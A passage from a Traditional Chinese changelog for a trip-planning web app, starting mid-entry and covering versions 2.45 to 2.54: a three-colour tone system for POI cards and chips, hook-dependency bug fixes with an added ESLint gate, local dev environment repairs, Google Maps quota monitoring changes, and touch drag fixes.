  - `destinationTone(countries)`：常見國家**錨定**（日本=accent 柔褐、台灣=sage、韓國=pink，沿用舊 `coverClass` 的 `.includes` + JP>KR>TW 優先序），其餘國家 deterministic hash **輪替**三色（每國穩定一色、可擴到任何國家、不退化成全 neutral；空/未知 → accent）。
  - 字一律 `--color-foreground`/`--color-muted`（不用 `--tone-deep` 當字 —— light mode sage/粉 deep 對 subtle 對比 <4.5:1；色由 cover + 卡底承載）。對比 light/dark 皆過 WCAG（title 10–14:1、meta 4.8–5.9:1、avatar 7.3–12:1）。
  - 取代舊的 `--color-cover-*` 國家別 cover 漸層 token（jp/kr/tw/other，連 `coverClass` 一併移除 —— 改用三色系統後已 dead）。
  - 註：這是三色的 **categorical / wayfinding 用法**（粉在此 = 某目的地，非 POI 語意的吃/收藏）；DESIGN.md「非-POI 頁的分色」章已記此 context-dependent 例外。canonical mockup：`docs/design-sessions/2026-06-07-trips-list-by-destination.html`。
  - TDD：`trips-destination-tone.test.ts`（錨定 + hash 穩定性 + 分布 + 優先序 + 空值，6 cases）。

## [2.54.7] - 2026-06-07

### Added
- **三色擴到 `EditableCategoryChip`（可編輯分類 chip）** — 一次點亮多頁的分類 chip：此共用元件用於 `EditEntryPage`（master + 備選）、`ChangePoiPage`（mode=new 搜尋結果）、`AddStopPage`（搜尋結果）。chip 依其分類 `value` 上 tone（`poiTypeToTone(value)`）：
  - 淡 tone 底（resting `--tone-subtle`）+ hover 深一階 `--tone-bg` + open/focus 的 `--tone` 框。
  - **字與 icon 一律 `--color-foreground`（~13:1）**，不塗 `--tone-deep` —— light mode 下 deep 對 `--tone-subtle` sage 僅 2.81:1（< 3:1 非文字門檻）。tone 由 chip 底色 + 框承載。
  - 顯式設 `--tone-*`（不靠繼承）—— chip 常被包進已設 `--tone-*` 的 tone 卡（如 EditEntryPage POI 卡）內，靠繼承會拿到卡的 tone 而非 chip 自己 `value` 的。neutral 顯式回 accent。
- 至此非地圖的 POI/分類顯示與編輯面三色全到齊。

## [2.54.6] - 2026-06-07

### Added
- **三色擴到 EditEntryPage（編輯停留點頁）的 master POI 卡** — POI summary 卡（`.tp-edit-entry-poi`）依該 POI 的分類上 tone，與收藏卡 / 加入行程摘要 / 時間軸卡同視覺語言：
  - 卡身 `--tone-subtle` 淡底 + `--tone` 左邊（3px）；icon badge `--tone-bg` 底 + `--color-foreground` 字（**不**用「填滿 `--tone` + 白字」—— sage/粉太淺、白字對比不足；也不用 `--tone-deep` 字 —— light mode 下 deep 對 `-bg` 對比 <3:1，WCAG 非文字 fail。`--color-foreground` 隨 light/dark 翻轉，對 `--tone-bg` 一律 ~10:1）。tone 由 badge 底色承載。
  - tone 依 `poiTypeToTone(poiInfo.poiType)`，`poiType` = POI 的 `master.type`（與同頁 icon / 可編輯 category chip / label 同源）。改 category chip 時卡 tone 即時更新（餐廳→粉、住宿/交通→sage、景點/購物/活動→柔褐）。
  - neutral 顯式回 accent，不靠 `var()` fallback，避免被有設 `--tone-*` 的祖先繼承汙染。
  - 註：tone 依「POI 實際（可編輯）分類」而非時間軸的 entry travel-type overlay，與可編輯 chip 語意一致；未分類 POI（`master.type` null）顯 accent（同其 景點 預設）。

## [2.54.5] - 2026-06-07

### Tooling / Correctness（v2.54.4 的根因預防 follow-up）
v2.54.4 的「自訂 POI 分類存錯」是 hook 依賴陣列漏列卻無人擋（repo 原本完全沒有 ESLint）。本版補上守門並清掉同類隱患：

- **導入最小 ESLint（`eslint.config.mjs`）** — 只開 `react-hooks/rules-of-hooks` + `react-hooks/exhaustive-deps`（皆 error），**不**採用其他 style 規則或 react-hooks v7 的 React Compiler 系列，精準鎖定 hook 依賴 bug class、避免一次掃出無關 noise。加 `npm run lint` script + CI gate（`.github/workflows/ci.yml`，tsc 之後）。
- **修掉全部 13 個既有 exhaustive-deps 違規**（10 處）：
  - `ChangePoiPage`：**去掉包整個 render 的 `main` useMemo**（直接 return JSX），對齊本來就正確的 `AddStopPage`。這個「手維護 30 項 dep array」正是 v2.54.4 的 footgun，移除後「加 state 忘了改 dep」這類 bug 結構上不再可能。
  - `DaySection`：`timeline` 用 `useMemo` 穩定 reference（`?? []` 每 render 造新陣列、讓 4 個下游 memo 永不命中）。
  - `AddPoiFavoriteToTripPage`：`TIME_RE` regex 提到 module scope（原本在 render 內每次重建）。
  - 補穩定依賴：`InfoSheet`（panelRef）、`ChatPage`（setActiveTripId）、`PoiFavoritesPage`（favorites.length）、`TripPage`（navigate + resolveState，受 initialScrollDone latch 保護）。
  - 3 處刻意 `eslint-disable` 附理由：`usePlacesAutocomplete`（ensureSessionToken 只碰 ref，列入會破壞 debounce）、`useRoute`（刻意只依賴 from/to 的 lat/lng 原始值，避免物件參考變動就重抓）、`GlobalMapPage`（mount-only 初選，activeTripId 變動由另一個 effect 處理）。
- 全為 behaviour-preserving（補的依賴皆穩定 / 冗餘 / 受 latch 保護）；vitest 386 檔 3333 測 + tsc + lint 全綠。

## [2.54.4] - 2026-06-07

### Fixed
- **自訂 POI 分類存錯（一律存成「景點」）** — `ChangePoiPage` 自訂 tab 用 `CategoryPicker` 選分類後，不論選哪個都被存成 `attraction`（景點）。Root cause：`customCategory` state 是 v2.50.0 才加的，但從沒被加進兩個既有的 dependency array：
  - `handleSubmit` (`useCallback`) 的 deps 漏了 `customCategory` → callback 閉包卡在初始 `'attraction'`，送出 payload 的 `type` / `poi_type` 永遠是 `'attraction'`（**資料寫錯，使用者實際回報的 bug**）。
  - `main` (`useMemo`) 包整個 render 的 deps 漏了 `customCategory`（與 `customDestinations`）→ memoized JSX 在點分類時不重算，picker 視覺停在初始選取（prod 觀察到的「點了不會動」）。
  - 修法：把 `customCategory` 補進 `handleSubmit` deps、把 `customCategory` + `customDestinations` 補進 `main` deps（`customDestinations` 原本只靠 `customInitialCenter` 間接帶入，改顯式列出）。
  - 新增 behavioural regression test（`change-poi-custom-category.test.tsx`）：render 真實頁面、依 title→coord→分類順序操作，斷言送出 payload 的 `type` 為所選分類。純 source-grep contract test 抓不到此 runtime bug。
  - 旁證確認 `AddStopPage`（同樣用 `CustomPoiForm`）**無此 bug** — 它的 `handleConfirm` deps 已含 `customCategory`，且 render 非 memoized。此問題僅 `ChangePoiPage` 的 `main` useMemo + handleSubmit 漏列所獨有。

## [2.54.3] - 2026-06-07

### Fixed (本機 dev / stage 環境修復)
調查「自訂 POI 分類 picker」prod bug 時發現本機 dev 環境多處壞掉、無法重現，連帶修好：
- **`/api/oauth/userinfo` 認 mock auth** — 原本只用 `requireSessionUser`（讀 session cookie），忽略 `_middleware` 的 `context.data.auth`。本機 mock auth 無 session cookie → page-load 探測拿 401 → 前端登不進。改用 `getAuth(context)`，無才 fallback `requireSessionUser`（保留未登入 401）。注意：`_middleware` 對所有 `/api/oauth/*` 設 `auth=null`，**唯獨 DEV_MOCK_EMAIL path 在該 short-circuit 前 decorate**，所以這實際只對本機 mock 生效；prod（無 DEV_MOCK_EMAIL）auth 為 null、照舊走 `requireSessionUser` fallback。
- **`dev:init` 加 `--env production`** — D1 binding 在 `[[env.production.d1_databases]]`，本機 `wrangler d1` 指令不加 `--env production` 會 "Couldn't find a D1 DB"。
- **`npm run dev` 加 `--d1 DB`** — `wrangler pages dev` 不會自動注入 env.production binding → `env.DB` undefined → functions 500。`--d1 DB` 綁本機 D1（讀 init 同步的 `hash("DB")`；pages dev 不支援 `--env`）。
- **`npm run dev:staging` 修 `--env preview`（stage 環境）** — `wrangler pages dev` 根本不支援 `--env`（會直接報「Pages does not support the --env flag during local development」），所以 dev:staging 一啟動就死。改 `--local --d1 DB -b ENVIRONMENT=preview`：綁同一份本機 D1（prod 資料）、用 `-b` 把 `ENVIRONMENT` 蓋成 `preview`（實測 `-b` 勝過 `.dev.vars`），mock auth 在 preview 也允許。dev 與 stage 兩個本機環境都通。
- **`.dev.vars.example` 補 `ENVIRONMENT` + `ALLOW_DEV_MOCK`** — v2.33.100 SEC-6 fail-closed guard 要這兩個 + `DEV_MOCK_EMAIL` 三者齊全才允許 mock auth，原本沒文件化。
- **`backup-prod-d1.sh` JSON parse robust** — wrangler 在 `--json` stdout 前印 deprecation warning → `json.load` JSONDecodeError。改從第一個 `[` 起 parse。

> 純本機開發工具修復，無 production 行為改動（prod userinfo 仍走 `requireSessionUser` session-cookie 驗證，與原本相同）。

## [2.54.2] - 2026-06-07

### Added
- **三色擴到編輯/輸入表單** — tone 從「顯示卡」延伸到使用者輸入面：
  - **分類選擇器 `CategoryPicker`**：8 格分類 tile 各帶 `data-tone={poiTypeToTone(type)}`，**選中態**用該分類自己的 tone（淡底 + `-deep` 字 + tone 描邊），取代原本一律柔褐。picker 等同三色 legend — 選「餐廳」亮粉、「住宿」亮 sage、「景點/購物」亮柔褐，一眼對得起時間軸卡的配色。
  - **加入行程精靈的 POI 摘要框 `.tp-form-poi-summary`**（`AddPoiFavoriteToTripPage`）：依加收藏的 POI 類型上 tone（淡底 + border-left + eyebrow `-deep`），與該 POI 在收藏/時間軸的顏色一致。
- 至此三色 tone 涵蓋顯示面（時間軸卡 / 展開明細 / StopLightbox / 收藏卡 / 探索卡）與編輯面（分類 picker / 加入行程摘要）。

### Correctness
- **Direct mode 摘要 tone 正規化** — 從探索頁 ➕ 進來的 `/add-to-trip?category=…` 帶的是 raw Google primaryType（如 `lodging`），直接餵 `poiTypeToTone` 會落 neutral（暖褐），跟探索卡的 sage 不一致。摘要 tone 改 `poiTypeToTone(mapGooglePrimaryTypeToPoiType(...))` 先正規化（與同檔送 API 的 poi_type 一致），達成「同一 POI 跨頁同色」。
- **分類 picker 鍵盤 focus 不蓋選中色** — `:focus-visible` 改用 `outline`（原 inset box-shadow 會蓋掉 `.is-active` 的 tone 選中框，tab 到已選餐廳/住宿 tile 時粉/sage 框被換成 accent）。outline 與選中框正交，兩者並存。
- **neutral 防繼承汙染** — picker tile 與摘要框的 `data-tone="neutral"` 顯式定義 `--tone: accent`，不靠「無規則→var() fallback」，避免被有設 `--tone-*` 的祖先繼承到非預期 tone。

## [2.54.1] - 2026-06-07

### Added
- **探索頁 POI 卡卡身三色**（補 v2.54.0 暫緩項）— `.explore-poi-card` 依 POI 類型（`poiTypeToTone(mapNominatimCategory(poi.category))`）上同色系淡底 + 類型標籤 `--tone-deep` 上色。裝飾性 cover 8 色照片佔位維持不變（只動卡身，不與照片衝突）。至此所有「顯示卡」（時間軸卡 / 展開明細 / StopLightbox / 收藏卡 / 探索卡）三色到齊。

## [2.54.0] - 2026-06-07

### Added
- **三色擴到收藏/探索/詳情** — 三色 tone 從行程表延伸到更多面：
  - **StopLightbox 全螢幕景點詳情**依 stop 類型上 tone 色（header 淡底 + 類型標籤 + meta pill / 說明卡 / 地點卡背景 + icon），與時間軸卡片一致。
  - **收藏頁 `.favorites-card`** 依 POI 類型上同色系淡底（新增共用 `poiTypeToTone(poiType)`，因收藏/探索頁用 `PoiFavoriteRow`/`PoiSearchResult` 非 `TimelineEntryData`）。
  - **收藏/愛心 = 第三色粉**：探索頁 POI 卡的「♡ 已收藏」愛心鈕 + 「已加入收藏」按鈕 → `--color-accent-3`（粉），與卡片 tone 無關、永遠粉，呼應 spec「收藏/愛心 = 粉」。
- `poiTypeToTone()` helper（timelineUtils）：canonical poiType → tone，與 `deriveTypeMeta` 一致。

> 探索頁卡卡身的 tone tint 暫緩（該卡有裝飾性 cover 漸層，套 tone 會衝突，後續再處理）。

## [2.53.1] - 2026-06-07

### Fixed
- **stop 展開明細沒套到 tone 同色（v2.53.0 漏修）** — 展開的 `.tp-rail-detail` 是 `.tp-rail-item` 的 **sibling**（非後代），拿不到繼承的 `--tone-*`，背景退回中性 secondary 奶油。改在 `.tp-rail-detail` 自帶 `data-tone={meta.tone}` + 把 `--tone-*` 變數定義同時套到 `.tp-rail-detail[data-tone]`，展開面板與卡片真正同色系。加 render 回歸測試鎖 detail 必帶 `data-tone`。

## [2.53.0] - 2026-06-07

### Changed
- **三色 tone 對應調整** — 依使用回饋重新分配：**用餐 → 粉**（含咖啡 café）、**住宿 → sage 綠**、**活動 → 柔褐**。其餘不變（景點/購物 柔褐、交通/停車 sage、備選/收藏 粉）。記憶法：玩/看/買=柔褐、住/移動=sage、吃=粉。改 `deriveTypeMeta` 的 `tone`。
- **stop 展開明細與卡片同色** — 點開 stop 的 `.tp-rail-detail`（景點說明/備註/actions 面板）背景 + 邊框改繼承該 stop 的 `--tone-subtle`/`-bg`（原 `--color-secondary` 中性奶油），展開區與卡片同色系一體；neutral 類型 fallback 回 secondary。
- SoT 同步：`DESIGN.md`（Approach / Stop Type Color Convention 表 / Design Principles）+ canonical mockup。

## [2.52.0] - 2026-06-06

### Changed
- **柔褐三色行程表主題：時間軸卡片依類型分色，三色一眼可辨** — 解決 v2.51 三色「不明顯」（sage 只在小 icon、粉沒上、整頁幾乎全柔褐）。行程表時間軸卡片改依 POI 類型上**同色系淡底**：一般 POI（景點/餐廳/購物/住宿）柔褐、交通 sage 綠、活動／備選／收藏粉。`deriveTypeMeta` 新增 `tone`（accent/sage/pink/neutral）驅動 `.tp-rail-item[data-tone]`（取代 `data-accent`）：卡片 `-subtle` 底 + 同色系 ghost icon 階梯（icon 底 `-bg` → glyph/描邊 `-deep`，卡片→icon→glyph 同色相由淺到深）+ 類型標籤/dot/caret 同步上色；neutral 走 `var()` fallback 回原中性樣式。
- **交通 travel pill 改 sage 描邊式** — 透明底 + 1.5px sage 邊 + sage `-deep` 字/icon（取代原填滿 secondary 底），交通段一眼可辨。
- **備選景點卡改第三色粉底** — `.tp-rail-poi-card` 用 `--color-accent-3` 系。

### Fixed
- **深色模式粉色太暗讀不出** — `body.dark` 的 `--color-accent-3-subtle` `#33232A`→`#4A2A3A`、`-bg` `#43303A`→`#6B3F52`，深色活動/備選卡的粉與 sage 綠彩度相當。
- **sage/粉 tier token 被 Tailwind tree-shake 掉** — `--color-accent-2-*` / `--color-accent-3-*` 的 `-deep/-subtle/-bg` 階層先前無人引用，Tailwind 4 `@theme` 不 emit（prod 取值為空）。新 `data-tone` 規則引用後正常 emit（build 確認）。

> 設計 SoT 同步：`DESIGN.md`（Approach / Light·Dark 表 / Stop Type Color Convention / Stop Card / Travel Connector / Design Principles 全改三色）+ canonical mockup `docs/design-sessions/2026-06-06-three-color-trip-theme.html`。

## [2.51.0] - 2026-06-06

### Changed
- **三色系統第一階段：主色從 terracotta 改為柔褐 `#A97A4A`** — 參考 mamahoikuen.jp 暖柔三色，主色（CTA / active / link / 景點·餐廳 icon / chip / rating）全站從 `#D97848` 改 `#A97A4A`，整體更柔。同步對齊 email 品牌色、theme-color meta、地圖 marker、trip 封面漸層、info token。
- **交通資訊改用第二色 sage 綠 `#A8BAAA`** — `TravelPill`（車程/步行）icon 改 sage，與主色形成冷暖分工。
- **清除全站殘留 terracotta hardcode** — 分享 modal（`ShareLinkModal` pill/按鈕/tint 家族 `#d97848`/`#fbeee4`/`#b85c2e`/`#f7dfcb`）、列印樣式（`tripPrintStyles` 含封面漸層 `#f0935e`）、6 個 auth 頁背景光暈 `rgba(217,120,72,*)`、地圖 focused marker outer ring、cover-kr/cover-tw token 全部對齊柔褐 token 值（accent `#A97A4A`／deep `#8A6038`／bg `#E9DBC8`／subtle `#F4EDE3`）。

### Fixed
- **深色模式 info token 仍是舊 terracotta** — `body.dark` 的 `--color-info` 漏改，淺色已柔褐、深色卻還橘。對齊深色 accent `#CBA06E`。
- **深色模式 accent e2e 斷言過時** — `tokens-layer.spec.ts` dark accent 仍斷言舊 `#E89968`，更新為 `#CBA06E`（CI 紅燈根因）。

### Added
- **三色 token `--color-accent-2`(sage 綠) / `--color-accent-3`(玫瑰粉)** — light/dark 各 4 階，供逐步落地。完整 spec 見 `docs/design-sessions/2026-06-06-three-color-system.md`。

> 三色系統遷移中：主色柔褐 + 交通 sage + 全站 hardcode 清除已落地；第三色粉（收藏/備選）+ 完整 DESIGN.md 表格後續。

## [2.50.3] - 2026-06-05

### Fixed
- **桌機版分類 picker 攤開鬆散、一行卡死 4 欄** — `CategoryPicker` 的 grid 寫死 `repeat(4, minmax(0,1fr))`，不論版面多寬都鎖 4 欄，桌機把每欄撐到 ~160px、icon 周圍大量留白。改 `repeat(auto-fit, minmax(54px, 1fr))`，一行欄數由容器寬度決定：寬版面（自訂景點表單、編輯景點卡片）一排放滿 8 個分類，窄手機自動 reflow 成 4-5 欄。
- **編輯景點 popover 桌機孤零零靠左、右側大片空白** — `EditableCategoryChip` popover 桌機（≥768px）改 absolute 浮層 + `min(512px, calc(100vw - 32px))` 寬度，8 個分類一行排開。用 absolute（而非撐寬 inline-block wrap）以免把 chip 同列的兄弟元素（如備選列星等）擠到下一行。
- **新增景點搜尋卡桌機 popover 被裁成碎片** — 搜尋卡 `.tp-add-stop-card` 是 `overflow:hidden` + ~331px 窄，桌機 absolute 浮層會被卡片裁掉。新增 `compact` prop：這類窄／overflow 容器維持手機式 in-flow 緊湊 popover（撐高卡片、不被裁切），不套桌機寬浮層；`dropUp`（精靈底部列）同樣排除。

### Changed
- `EditableCategoryChip` popover 陰影硬編碼 `rgba(0, 0, 0, 0.22)` 改用 `var(--shadow-lg)` token，補上 dark mode／高對比模式的陰影適配。

## [2.50.1] - 2026-06-04

### Fixed
- **分類 picker 在「新增景點」精靈底部列水平溢出** — v2.50.0 的 `dropUp` picker 用 `left: 0` 從靠右的 chip 彈出，288px 寬度衝出右邊界（prod QA 實測溢出 129px），購物/停車/景點/其他 4 格被切掉點不到。改 `right: 0` + 開啟時 `useLayoutEffect` 量測並 `transform` 水平夾回 viewport（左右各 8px margin），任意 chip 位置（短名置中／長名靠右）8 格皆完整顯示。

## [2.50.0] - 2026-06-04

### Added
- **「新增景點」精靈搜尋流程也能當場改分類** — v2.49.0 的可編輯分類 chip 原本只在 AddStopPage（`/add-stop`，行程頁「＋加景點」）有；另一個入口「新增景點」精靈走 `/add-entry` → `ChangePoiPage(mode=new)`，過去只有自動分類、不能當場改。現補上：選了搜尋結果後，底部操作列出現可編輯分類 chip，預設帶 `mapGooglePrimaryTypeToPoiType` 自動推導，可改後再加入。兩條加景點路徑體驗一致。
- **`EditableCategoryChip` 新增 `dropUp` prop** — 在 fixed/sticky bottom bar 等下方無空間處，picker 改向上彈出（absolute），避免被 viewport 底切掉、下排分類點不到。

### Fixed
- **對抗式 review 修復**（ChangePoiPage chip，prod QA 後 follow-up）：picker 在固定底部列向下彈出被切掉（→ `dropUp` 向上）、底部列無 `flex-wrap` 在窄螢幕溢出（→ scoped override）、切換選取時殘留展開的 picker（→ selection-scoped `key` remount）、選 favorite 未 reset 分類覆寫（→ 補 reset）。
- **分類選單在手機太窄狹長** — `EditableCategoryChip` 的 picker 因 `.tp-cat-chip-wrap` 是 inline-block 被壓成 min-content 窄條（4 格擠成 ~42px、又高又窄）。base `.tp-cat-chip-pop` 加 viewport-aware `min-width: min(288px, calc(100vw - 32px))`，tile 撐到 ~62px 舒適大小。三處 chip（EditEntryPage 正選/備選、AddStopPage、ChangePoiPage）一併改善。

## [2.49.0] - 2026-06-04

### Added
- **可自己更改景點分類（poi_type），橫跨 3 介面** — 過去分類只能在「新增自訂景點」時選，既有／搜尋加入的景點沒地方改。
  - **加入搜尋景點時**：AddStopPage 搜尋結果選取後顯示可編輯分類 chip，預設帶 Google `primaryType` 自動推導的分類（`mapGooglePrimaryTypeToPoiType`），可當場覆寫（per-result）。
  - **編輯正選／備選**：EditEntryPage 的 master 正選 + 每個 alternate 備選分類，從唯讀 label 改為可編輯（重用 CategoryPicker Variant C 8 格 icon grid）。
  - 新元件 `EditableCategoryChip`（icon + label + ✎）展開既有 CategoryPicker。

### Changed
- **後端 PATCH `/api/trips/:id/entries/:eid/pois/:poiId` 接受 optional `poi_type`** — whitelist 驗證後 collision-safe re-point：`findOrCreatePoi({name, type:newType})` 取「同名 + 新分類」master，改 `trip_entry_pois.poi_id` 指向，不 mutate 跨 entry 共用的 `pois.type`。撞既有同名同類 row 自動 dedup、永不建重複。
- **`mapGooglePrimaryTypeToPoiType` 修正 prepared-food `*_shop`** — `ice_cream_shop`／`dessert_shop`／`donut_shop` 等改歸 restaurant（原因含 `shop` 子字串被誤判 shopping）；`barber_shop`／`gift_shop` 仍 → shopping。mapper + migration 0079 buckets 同步。

### Fixed
- **re-point 資料保真** — 換分類建新 clone 時帶上來源 POI 的 lifecycle（`status`／`status_reason`／`status_checked_at`，migration 0051），「永久歇業」的 POI 換分類後不再被重設為 active、歇業警告不再消失。
- **EditEntryPage POI icon drift** — 移除本地 `POI_TYPE_ICON`（漏 `other` key → other 類顯示成 attraction pin），改用 canonical `CATEGORY_ICON`。
- **備註編輯器鍵盤提示在手機誤顯** — inline 備註編輯器的 `⌘ + ↩ 完成 · esc 關閉` 桌機鍵盤捷徑提示，在觸控裝置（手機／平板，無 ⌘/esc 鍵）也顯示。改用 `@media (hover: none) and (pointer: coarse)` 在觸控裝置隱藏。同源兩處一起修：EditEntryPage `PerPoiNoteRow` + TimelineRail inline note edit。

## [2.48.1] - 2026-06-04

### Fixed
- **iOS 手機點輸入框畫面放大、然後可左右橫滑** — `css/tokens.css` base 規則 `button, input, select, textarea { font-size: inherit }` 讓沒套 `.tp-input-long` / `.tp-input-short` 的 input 繼承父層字級；父層 <16px（footnote 14px / caption 12px / caption2 11px）時，iOS Safari 一聚焦就自動放大 viewport → 放大後頁面比 viewport 寬 → 可左右滑。改對 `input, select, textarea` 疊 `font-size: max(16px, 1em)`（≥16px 底線、保留較大的繼承字級），buttons 不含（不觸發放大）。`.tp-input-long`(16px) / `.tp-input-short input`(22px) 系統因 class 特異性更高不受影響。附 regression test 鎖。與 v2.46.1 EditTripPage minmax 橫滑修為不同 root cause（放大觸發 vs grid column 上限）。

## [2.48.0] - 2026-06-04

### Changed
- **Google Maps 用量監控改「免費額度 headroom」模型** — 2025/3 起 Maps 取消 $200 月抵免、改各 SKU 免費額度（Essentials 10K / Pro 5K / Enterprise 1K events/月，不共用池）。每日報告從「💰 MTD $X / $200」改為「🗺️ 免費額度: 最高 <SKU> N% (used/cap) · 真實付費 $」。任一 SKU ≥80% 示警、≥90% 紅燈，在跨入付費前預警。實測本專案全在免費額度內 → 真實月花費 $0（最高 Routes ~48%）。
- **Cloud Monitoring 用量改按真實 `method` label 分組** — 刪除會錯算的 host→name 對照表（`GCP_API_TO_SERVICE` 把新版 Places API 全算成 place_details）。改 group by consumed_api `method`（SKU 計費維度），免費額度依 request field mask 對應 tier（Search/Details 含 rating/hours/phone → Enterprise 1K；Autocomplete/Routes/Dynamic Maps → Essentials 10K）。
- **`google-quota-monitor` kill-switch 改 alert-only** — 不再自動鎖 Maps（自動鎖 = 整站 503 outage，不值得為免費額度邊緣的小錢）；接近上限只示警，要停由 admin 手動 `POST /api/admin/maps-lock`。

### Fixed
- **每日報告 Google 金額「忽高忽低」root cause（三層 bug）** — (1) `_gcp_monitoring.ts` 讀錯 env 變數名（`GCP_SERVICE_ACCOUNT_KEY_JSON` vs prod 與 `_types.ts` 實際的 `GOOGLE_CLOUD_SA_KEY` / `GOOGLE_CLOUD_PROJECT_ID`）→ 永遠 fallback 假數據；(2) MTD 用「今日 dailyCost × 當月日期」投射而非累加 → day-over-day 亂跳甚至變少（真實 MTD 不可能變少）；(3) D1-proxy fallback 用寫死假常數（directions=50 等 → 假底 $0.4433）。修：讀對 env 名、查真實 month-to-date counts、移除假數據 fallback。
- **GCP 拿不到改顯示錯誤而非假數字** — `/api/admin/quota-estimate` 在 Cloud Monitoring 無法取得時回 502 `MAPS_UPSTREAM_FAILED`（對齊 `route.ts` / `poi-search.ts` 慣例），每日報告浮出「用量監控異常（GCP 無法取得）」而非靜默假金額（修舊的 `warning && !error` silent swallow）。

## [2.47.0] - 2026-06-04

新增景點自動分類 + 行程拖曳/觸控捲動修復（兩個獨立 bug，全程 TDD；含對抗式 review 後再修正 1 HIGH + 3 MED finding）。

### Added
- **新增景點自動對應類別** — 加入行程的各路徑（AddStopPage 搜尋/收藏、AddPoiFavoriteToTripPage direct、ChangePoiPage mode=new + 非 new 自訂）改用 `mapGooglePrimaryTypeToPoiType` 把 Google `primaryType` 對應成 whitelist `poi_type`（POST /entries）或 `type`（find-or-create）後送出，後端不再 fallback 'attraction'。cafe→餐廳、車站→交通、購物中心→購物、樂園/健身→活動。mapper 用 underscore token 邊界 `(?:^|_)x(?:_|$)` 正確處理 snake_case 複合 enum（`wine_bar`/`food_court`/`internet_cafe`），且不誤判 `barber_shop`/`spanish_restaurant`。同一 mapper（`mapNominatimCategory` 保留為 deprecated alias）順帶修正 Explore/收藏頁顯示 label。
- **自訂景點類別選擇器** — `CategoryPicker`（8 類 icon grid，mockup 簽核 Variant C，role=radiogroup、tap≥44px、純 tokens），接進共用 `CustomPoiForm`，讓自訂 stop（無 Google 來源）可當場選/改類別；`aria-labelledby` 接可見「類別」label，可見/語意名稱一致。
- **migration 0079 — backfill poi_type** — 把既有 type='attraction' 但 `category`（Google primaryType）對應到其它類別的 POI 重新分類。collision-safe（`NOT EXISTS` 防撞既有目標列 + `MIN(id) GROUP BY name` 防同句自撞，守 `UNIQUE(name,type)` migration 0018）；token-boundary LIKE（`ESCAPE '\'`）與前端 mapper 一致；idempotent、純 data UPDATE 無 schema 變更、無 rollback 需求。

### Fixed
- **行程景點拖曳與觸控捲動衝突** — TimelineRail 握把的無延遲 `PointerSensor`(8px) 在觸控時（pointer 事件）搶在 `TouchSensor`(200ms) 之前啟動拖曳，加上 `.tp-rail-grip` 的 `touch-action:none` 吃掉原生捲動 → 垂直滑動誤判成拖曳。改 `useDragDrop`：`includeTouch` 時用 `MouseSensor`（桌機即時 8px）＋ `TouchSensor`（觸控 200ms 長按）取代 `PointerSensor`，握把 `touch-action` 改 `pan-y`。桌機即時拖曳不變；觸控快速垂直滑動＝捲動、長按＝進入拖曳（業界標準 reorder 手勢）。stylus-only-pointer 觸控裝置 fallback 鍵盤排序（已註明的窄缺口）。

## [2.46.1] - 2026-06-03

### Fixed
- **編輯行程頁手機版橫向左右滑動** — `.tp-edit-page-shell` 原本是 block，缺 column 上限保險，被最寬子內容撐開時 page body 比 viewport 寬 → 手機橫滑。改 grid + `grid-template-columns: minmax(0, 1fr)` 鎖 column 上限（與 EditEntryPage v2.32.3 / TripNotesPage v2.34.50 同一 root-cause pattern，非 `overflow:hidden` 硬裁）。附 regression test 鎖。註：現有 prod（5 行程 × 360/375/390px）重現不出特定元兇，此為該類 bug 的 root-cause guard；若特定 nowrap 元素仍撐寬需另補其 `min-width:0`。

## [2.46.0] - 2026-06-03

全 repo `/simplify` + `/review` 品質掃描（multi-agent workflow audit）：核心 `src` + `functions` + `scripts` 共 365 檔逐組 dual-lens 審查 + 對抗式 verify，套用 36 條 verified-behavior-preserving 修正（39 檔，淨 -76 行）。無 migration / schema / API contract / CSS 變更；tsc 0 error，3204 測試全綠。

### Changed
- **去重共用 helper**：分享 token 產生改呼叫既有 `generateOpaqueToken`（`_share.ts`，byte-identical）；weather `fetchWeatherForDay` 改用 `makeDefaultMg()` 預填 24 筆零值取代手寫三陣列 + else push 0。
- **拔除 dead code**：`_shared.ts` 寫入即 `void` 的 `rowId`；`_tripFormStyles.ts` 無 JSX 使用的 close-button CSS + 兩條未引用 `@keyframes`；`HourlyWeather` 永不命中的 `.hw-now` querySelector fallback；`ExplorePage` 恆回「全部地區」的 `defaultRegion` memo + 同步 effect（連帶移除未用的 `useActiveTrip`）；`TripNotesPage` 5 section 全覆蓋後不可達的 placeholder `else` 分支；`ChatPage` 兩條相同的 timestamp ternary 分支；`validate-authorize-request` PKCE 強制後恆為 `'S256'` 的死 ternary。
- **移除多餘 type cast**：`oauth-d1-adapter` sweepExpired return；`google-id-token` 的 `email_verified` / `azp`（`JwtClaims` 已具型別）；`mapDay` 把 `distanceM` 宣告進 `RawTravel` 取代 inline cast。
- **減少 re-render / 對齊既有寫法**：`NewTripContext` provider value `useMemo` 化；`ImportTripButton` catch 改用 `ApiError` type guard；`TimelineRail` `isLast` 改比對 `orderedEvents.length`；移除多餘 effect 依賴（`AddStopPage` 的 `tab`、`PoiFavoritesPage` 的 `favorites.length`、`InfoSheet` 的 `panelRef`）。
- **收斂查詢/守衛**：`entries/[eid]/copy.ts` source `SELECT *` → 實際使用的 5 欄；`pois/[id]` 移除 zero-row DELETE 前的多餘 `if` 守衛；`days/_merge.ts` 孤兒 `trip_entry_pois` 改 skip（FK 已防）取代隱藏不一致的 fallback bucket；`cron-shared` 去重 `cachePath()`；`tripline-api-server` 移除死 default 參數。
- **過時欄位/註解修正**：`permissions/[id]` 移除 migration 0047 已 DROP 的 `email`（audit diff bytes 不變）；`places/autocomplete` 與 `usePoiSearch`（`osm_id`→`place_id`）JSDoc/註解校正；`tripExport` `safeFileBase` 改 `export` 供呼叫端共用；`timeline.ts` `NavLocation` 移除與 `MapLocation` 重複的 `label`。

### Fixed
- **`session.ts` token `exp` 加 `Number.isFinite` 守衛** — `typeof NaN === 'number'` 且 `NaN < now` 為 false，原判斷會讓 `exp: NaN` 繞過過期檢查；收緊後僅接受有限數值（合法簽章 token 不受影響），純收緊 auth。
- **`notes/[type]/generate.ts` `clearTimeout` 移入 `finally`** — fetch 錯誤路徑原本漏清 abort timer。
- **`localStorage.lsRemove` 包 try/catch** — 對齊檔內其他 `ls*` 函式，locked-profile / 停用儲存不再丟例外。
- **`build-daily-check-msg.js` okItems 迴圈補 `details[k]` null 守衛** — 對齊既有 issues 迴圈，避免空值 deref。
## [2.45.0] - 2026-06-03

